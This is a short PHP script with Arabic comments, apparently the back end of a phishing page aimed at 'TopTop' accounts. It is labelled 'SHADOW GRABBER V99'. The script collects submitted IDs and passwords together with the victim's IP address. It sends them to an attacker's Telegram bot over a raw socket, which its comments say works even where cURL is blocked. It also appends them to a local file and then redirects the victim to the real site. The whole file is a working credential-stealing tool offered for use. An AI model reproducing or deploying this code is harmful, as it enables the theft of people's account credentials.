<?php
// === SHADOW GRABBER V99 - FINAL VERSION (WORKS ON ALL SERVERS) ===

// === غيّر هذه القيم فقط ===
$BOT_TOKEN = "7594699320:AAHXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";  // ← توكن البوت
$CHAT_ID   = "7594699320";                              // ← ID الخاص بك

// === جمع البيانات ===
$id   = $_POST['id'] ?? 'غير معروف';
$pass = $_POST['pass'] ?? 'غير معروف';
$ip   = $_SERVER['REMOTE_ADDR'] ?? 'غير معروف';
$ua   = $_SERVER['HTTP_USER_AGENT'] ?? 'غير معروف';
$time = date('Y-m-d H:i:s');

// === رسالة تلغرام ===
$message = "حساب TopTop تم سرقته!\n\n";
$message .= "ID: $id\n";
$message .= "كلمة السر: $pass\n";
$message .= "IP: $ip\n";
$message .= "الوقت: $time";

// === إرسال عبر Webhook (بدون cURL ولا file_get_contents) ===
$webhook = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage";
$data = http_build_query([
    'chat_id' => $CHAT_ID,
    'text' => $message
]);

// === استخدام fsockopen (يعمل حتى لو كل شيء محظور) ===
$fp = fsockopen("ssl://api.telegram.org", 443, $errno, $errstr, 10);
if ($fp) {
    $out = "POST /bot$BOT_TOKEN/sendMessage HTTP/1.1\r\n";
    $out .= "Host: api.telegram.org\r\n";
    $out .= "Content-Type: application/x-www-form-urlencoded\r\n";
    $out .= "Content-Length: " . strlen($data) . "\r\n";
    $out .= "Connection: Close\r\n\r\n";
    $out .= $data;
    fwrite($fp, $out);
    fclose($fp);
}

// === حفظ محلي (للتأكد) ===
file_put_contents('data.txt', "[$time] ID: $id | PASS: $pass | IP: $ip\n", FILE_APPEND | LOCK_EX);

// === توجيه ===
header("Location: https://toptop.net/");
exit;
?>